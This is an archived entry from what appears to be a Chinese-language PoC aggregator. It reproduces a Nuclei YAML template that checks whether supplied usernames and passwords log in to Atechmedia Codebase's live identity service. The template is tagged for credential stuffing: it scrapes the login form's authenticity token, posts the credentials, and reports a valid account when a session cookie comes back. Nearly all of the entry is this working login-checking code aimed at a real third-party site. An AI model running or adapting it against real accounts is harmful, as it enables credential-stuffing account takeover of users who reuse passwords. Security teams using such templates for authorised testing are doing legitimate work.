---
title: 'atechmedia-codebase-login-check: Atechmedia/Codebase Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Atechmedia Codebase
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/atechmedia-codebase-login-check.yaml
biupoc_url: https://poc.biu.life/ti/u9hRZ6-7M8i1mAOPpUYT4c2mWxGRxzMp7Bbq976sVzUfUcuoGD3TIZNcI1bgbl-VZNKRqQt3awAvSAvqmkFh67L74qt0l-7p
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://nuclei-templates.com/vulnerability/dast/
- https://identity.atechmedia.com/login/codebase
- https://www.codebase.com/
- https://identity.atechmedia.com/
---

# atechmedia-codebase-login-check: Atechmedia/Codebase Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u9hRZ6-7M8i1mAOPpUYT4c2mWxGRxzMp7Bbq976sVzUfUcuoGD3TIZNcI1bgbl-VZNKRqQt3awAvSAvqmkFh67L74qt0l-7p) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Atechmedia Codebase
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid Atechmedia/Codebase account.

## PoC

```yaml
id: atechmedia-codebase-login-check

info:
  name: Atechmedia/Codebase Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid Atechmedia/Codebase account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 2
  tags: cloud,creds-stuffing,login-check,atechmedia,codebase,vuln

self-contained: true

flow: |
  if (template["username"] && template["password"]) {
    http();
  }

http:
  - raw:
      - |
        GET https://identity.atechmedia.com/login HTTP/1.1
        Host: identity.atechmedia.com
        Referer: https://identity.atechmedia.com/login
      - |
        POST https://identity.atechmedia.com/login HTTP/1.1
        Host: identity.atechmedia.com
        Origin: https://identity.atechmedia.com
        Content-Type: application/x-www-form-urlencoded
        Referer: https://identity.atechmedia.com/login

        utf8=%E2%9C%93&authenticity_token={{url_encode(authenticity_token)}}&username={{username}}&password={{password}}&commit=Login

    extractors:
      - type: xpath
        name: authenticity_token
        part: body
        attribute: value
        internal: true
        xpath:
          - /html/body/div/div[2]/div/form/input[2]

      - type: dsl
        dsl:
          - username
          - password

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Set-Cookie: user_session'

      - type: status
        status:
          - 302
# digest: 4a0a0047304502207702c96f37a67711232fb16322a6bd349fb18eb8921ed348e999bfa96f863e25022100c218fe89b6dfa9fd182cd577dff65678584fdaae0b540ed816b7b93608f4a435:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_atechmedia-codebase-login-check-atechmedia-codebase-login-check.yaml`](../../pocs/2025/2025_atechmedia-codebase-login-check-atechmedia-codebase-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/atechmedia-codebase-login-check.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://nuclei-templates.com/vulnerability/dast/
- https://identity.atechmedia.com/login/codebase
- https://www.codebase.com/
- https://identity.atechmedia.com/
